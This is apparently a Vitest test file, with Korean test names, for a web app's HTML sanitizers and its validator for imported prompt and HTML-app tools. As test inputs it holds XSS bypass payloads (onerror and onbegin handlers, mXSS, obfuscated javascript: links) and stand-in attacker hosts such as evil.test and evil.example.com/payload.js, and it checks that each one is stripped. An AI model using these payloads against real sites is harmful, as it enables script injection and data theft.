import { describe, it, expect } from 'vitest';
import {
  isSafeHttpsUrl,
  sanitizeHtml,
  sanitizeExportHtml,
  validateImportedTool,
  parseImportedTools,
} from '../security';

describe('isSafeHttpsUrl', () => {
  it('https URL은 허용한다', () => {
    expect(isSafeHttpsUrl('https://example.com')).toBe(true);
  });

  it('http·기타 프로토콜은 거부한다', () => {
    expect(isSafeHttpsUrl('http://example.com')).toBe(false);
    expect(isSafeHttpsUrl('javascript:alert(1)')).toBe(false);
    expect(isSafeHttpsUrl('ftp://example.com')).toBe(false);
  });

  it('URL이 아닌 문자열은 거부한다', () => {
    expect(isSafeHttpsUrl('그냥 텍스트')).toBe(false);
    expect(isSafeHttpsUrl('')).toBe(false);
  });
});

describe('sanitizeHtml', () => {
  it('일반 태그는 보존한다', () => {
    expect(sanitizeHtml('<p>안녕하세요</p>')).toBe('<p>안녕하세요</p>');
  });

  it('script 태그를 제거한다', () => {
    const result = sanitizeHtml('<script>alert(1)</script><p>안전</p>');
    expect(result).not.toContain('<script>');
    expect(result).toContain('<p>안전</p>');
  });

  it('on* 이벤트 핸들러 속성을 제거한다', () => {
    const result = sanitizeHtml('<p onclick="steal()">텍스트</p>');
    expect(result).not.toContain('onclick');
    expect(result).toContain('텍스트');
  });

  it('javascript: 링크를 제거한다', () => {
    const result = sanitizeHtml('<a href="javascript:alert(1)">링크</a>');
    expect(result.toLowerCase()).not.toContain('javascript:');
  });

  it('iframe을 제거한다', () => {
    const result = sanitizeHtml('<iframe src="https://evil.test"></iframe><p>본문</p>');
    expect(result).not.toContain('<iframe');
    expect(result).toContain('<p>본문</p>');
  });

  it('<!DOCTYPE html>·<html>·<head>가 있는 전체 문서는 <style>과 <body> 내용만 추출한다', () => {
    // <div>로 그대로 감싸 파싱하면 <title>이 낱개 요소로 새어 나오는 등 구조가 흐트러졌다.
    const doc = [
      '<!DOCTYPE html>',
      '<html><head><title>제목</title><style>table{border:1px solid}</style></head>',
      '<body><table><tr><td>내용</td></tr></table></body></html>',
    ].join('\n');
    const result = sanitizeHtml(doc);
    expect(result).toContain('<style>table{border:1px solid}</style>');
    expect(result).toContain('<table>');
    expect(result).toContain('<td>내용</td>');
    expect(result).not.toContain('<title>');
  });

  it('전체 문서 안의 script·on* 속성도 동일하게 제거한다', () => {
    const doc = '<!DOCTYPE html><html><body><script>alert(1)</script><p onclick="x()">본문</p></body></html>';
    const result = sanitizeHtml(doc);
    expect(result).not.toContain('<script>');
    expect(result).not.toContain('onclick');
    expect(result).toContain('본문');
  });
});

// 예전 제거 목록이 놓치던 우회 경로와 문서 밖으로 값을 보내는 요소를 막는지 확인한다.
describe('sanitizeHtml 공격 사례', () => {
  const hasEventHandler = (html: string) => {
    const box = document.createElement('div');
    box.innerHTML = html;
    return Array.from(box.querySelectorAll('*')).some(node =>
      Array.from(node.attributes).some(attr => attr.name.toLowerCase().startsWith('on')));
  };
  const hrefs = (html: string) => {
    const box = document.createElement('div');
    box.innerHTML = html;
    return Array.from(box.querySelectorAll('[href], [xlink\\:href]')).map(node =>
      (node.getAttribute('href') ?? node.getAttribute('xlink:href') ?? '').replace(/\s/g, '').toLowerCase());
  };

  it.each([
    ['img onerror', '<img src="x" onerror="alert(1)">'],
    ['svg animate onbegin', '<svg><animate onbegin="alert(1)" attributeName="x" dur="1s"></animate></svg>'],
    ['대소문자 섞인 핸들러', '<p OnMouseOver="alert(1)">본문</p>'],
    ['math 변형 mXSS', '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>'],
    ['noscript 안의 이미지', '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>'],
  ])('%s: 이벤트 핸들러를 남기지 않는다', (_name, payload) => {
    expect(hasEventHandler(sanitizeHtml(payload))).toBe(false);
    expect(hasEventHandler(sanitizeExportHtml(payload))).toBe(false);
  });

  it.each([
    ['탭으로 끊은 javascript:', '<a href="java&#9;script:alert(1)">링크</a>'],
    ['엔티티로 쓴 javascript:', '<a href="&#106;avascript:alert(1)">링크</a>'],
    ['data:text/html 링크', '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">링크</a>'],
    ['svg xlink:href', '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>'],
  ])('%s: 실행 가능한 주소를 남기지 않는다', (_name, payload) => {
    for (const href of hrefs(sanitizeHtml(payload))) {
      expect(href.startsWith('javascript:')).toBe(false);
      expect(href.startsWith('data:text/html')).toBe(false);
    }
  });

  it('form·formaction으로 입력값을 문서 밖으로 보내지 못한다', () => {
    const result = sanitizeHtml('<form action="https://evil.test"><input name="a"><button formaction="https://evil.test">보내기</button></form>');
    expect(result).not.toContain('<form');
    expect(result).not.toContain('formaction');
    expect(result).not.toContain('evil.test');
    expect(result).toContain('보내기');
  });

  it('base·meta refresh·srcdoc을 제거한다', () => {
    const result = sanitizeHtml('<base href="https://evil.test/"><meta http-equiv="refresh" content="0;url=https://evil.test"><iframe srcdoc="<script>alert(1)</script>"></iframe><p>본문</p>');
    expect(result).not.toContain('<base');
    expect(result).not.toContain('<meta');
    expect(result).not.toContain('srcdoc');
    expect(result).toContain('<p>본문</p>');
  });

  it('조각 맨 앞의 <style>과 문서 서식(표·인라인 스타일·data 속성·내장 이미지)을 유지한다', () => {
    const html = '<style>.q{color:red}</style><section class="question" data-question-id="q1"><table style="width:100%"><tr><td>1</td></tr></table><img src="data:image/png;base64,iVBORw0KGgo=" alt="그림"></section>';
    const result = sanitizeHtml(html);
    expect(result).toContain('<style>.q{color:red}</style>');
    expect(result).toContain('data-question-id="q1"');
    expect(result).toContain('style="width:100%"');
    expect(result).toContain('src="data:image/png;base64,iVBORw0KGgo="');
  });

  it('전체 문서의 <head> 스타일은 유지하고 head의 base·meta는 버린다', () => {
    const doc = '<!DOCTYPE html><html><head><base href="https://evil.test/"><meta http-equiv="refresh" content="0"><style>p{margin:0}</style></head><body><p>본문</p></body></html>';
    const result = sanitizeHtml(doc);
    expect(result).toBe('<style>p{margin:0}</style><p>본문</p>');
  });
});

describe('sanitizeExportHtml(앱 밖으로 내보낼 때)', () => {
  it('문서를 열 때 바로 불러오는 원격 이미지·CSS를 걷어 낸다', () => {
    const html = [
      '<style>@import url("https://tracker.test/a.css");.bg{background:url(https://tracker.test/p.png) no-repeat}</style>',
      '<p style="background-image:url(//tracker.test/q.png)">본문</p>',
      '<img src="https://tracker.test/pixel.gif" alt="추적">',
      '<img srcset="https://tracker.test/2x.png 2x" alt="추적2">',
      '<svg><image href="https://tracker.test/s.svg"></image></svg>',
    ].join('');
    const result = sanitizeExportHtml(html);
    expect(result).not.toContain('tracker.test');
    expect(result).not.toContain('@import');
    expect(result).toContain('본문');
  });

  it('누르는 링크와 내장 이미지는 그대로 둔다', () => {
    const html = '<a href="https://www.neis.go.kr">나이스</a><img src="data:image/png;base64,iVBORw0KGgo=" alt="그림">';
    const result = sanitizeExportHtml(html);
    expect(result).toContain('href="https://www.neis.go.kr"');
    expect(result).toContain('src="data:image/png;base64,iVBORw0KGgo="');
  });

  it('앱 화면 정책은 원격 이미지를 남기고(앱 CSP가 막는다) 내보내기 정책만 지운다', () => {
    const html = '<img src="https://example.test/a.png" alt="그림">';
    expect(sanitizeHtml(html)).toContain('https://example.test/a.png');
    expect(sanitizeExportHtml(html)).not.toContain('https://example.test/a.png');
  });
});

// validateImportedTool가 통과시키는 최소 유효 도구
const validTool = {
  name: '요약 도구',
  description: '문서를 요약합니다.',
  category: 'admin',
  inputs: [
    { id: 'text', label: '원문', type: 'textarea', required: true },
  ],
  promptTemplate: '{text} 를 요약해줘',
};

describe('validateImportedTool', () => {
  it('유효한 프롬프트 도구를 통과시킨다', () => {
    const result = validateImportedTool(validTool);
    expect(result.ok).toBe(true);
  });

  it('프롬프트 도구 타입을 내부 표준값으로 정리한다', () => {
    const result = validateImportedTool({ ...validTool, toolType: 'ai-skill' });
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.tool.toolType).toBe('prompt');
  });

  it('이름이 없으면 거부한다', () => {
    const result = validateImportedTool({ ...validTool, name: '' });
    expect(result.ok).toBe(false);
  });

  it('잘못된 분류는 거부한다', () => {
    const result = validateImportedTool({ ...validTool, category: 'hacker' });
    expect(result.ok).toBe(false);
  });

  it('입력 항목 형식이 틀리면 거부한다', () => {
    const result = validateImportedTool({
      ...validTool,
      inputs: [{ id: 'x', label: 'y', type: 'select' }],
    });
    expect(result.ok).toBe(false);
  });

  it('객체가 아니면 거부한다', () => {
    expect(validateImportedTool(null).ok).toBe(false);
    expect(validateImportedTool('문자열').ok).toBe(false);
  });

  it('html-app 도구에서 위험한 HTML 요소를 거부한다', () => {
    const result = validateImportedTool({
      ...validTool,
      toolType: 'html-app',
      htmlContent: '<object data="x"></object>',
    });
    expect(result.ok).toBe(false);
  });

  it('정상 html-app 도구는 통과시킨다', () => {
    const result = validateImportedTool({
      ...validTool,
      toolType: 'html-app',
      htmlContent: '<div><h1>게임</h1><button>시작</button></div>',
    });
    expect(result.ok).toBe(true);
  });

  it('외부 주소를 참조하는 script 태그가 있는 html-app을 거부한다', () => {
    const result = validateImportedTool({
      ...validTool,
      toolType: 'html-app',
      htmlContent: '<div><script src="https://evil.example.com/payload.js"></script></div>',
    });
    expect(result.ok).toBe(false);
  });

  it('프로토콜 상대 주소(//evil...)를 참조하는 script 태그도 거부한다', () => {
    const result = validateImportedTool({
      ...validTool,
      toolType: 'html-app',
      htmlContent: '<div><script src="//evil.example.com/payload.js"></script></div>',
    });
    expect(result.ok).toBe(false);
  });

  it('인라인 script(자기 코드를 담은 스크립트)는 계속 허용한다', () => {
    // HTML 앱은 AI가 만든 인라인 자바스크립트로 동작하므로, 외부 참조가 없는
    // 인라인 script까지 막으면 정상 기능이 깨진다.
    const result = validateImportedTool({
      ...validTool,
      toolType: 'html-app',
      htmlContent: '<div><script>document.body.innerHTML = "안녕";</script></div>',
    });
    expect(result.ok).toBe(true);
  });
});

describe('parseImportedTools', () => {
  it('단일 도구 JSON을 배열로 반환한다', () => {
    const result = parseImportedTools(JSON.stringify(validTool));
    expect(result.error).toBeUndefined();
    expect(result.tools).toHaveLength(1);
  });

  it('도구 배열 JSON을 그대로 반환한다', () => {
    const result = parseImportedTools(JSON.stringify([validTool, validTool]));
    expect(result.tools).toHaveLength(2);
  });

  it('잘못된 JSON은 오류를 반환한다', () => {
    const result = parseImportedTools('{ 깨진 json');
    expect(result.tools).toHaveLength(0);
    expect(result.error).toBeTruthy();
  });

  it('하나라도 유효하지 않으면 전체를 거부한다', () => {
    const result = parseImportedTools(JSON.stringify([validTool, { ...validTool, name: '' }]));
    expect(result.tools).toHaveLength(0);
    expect(result.error).toBeTruthy();
  });
});
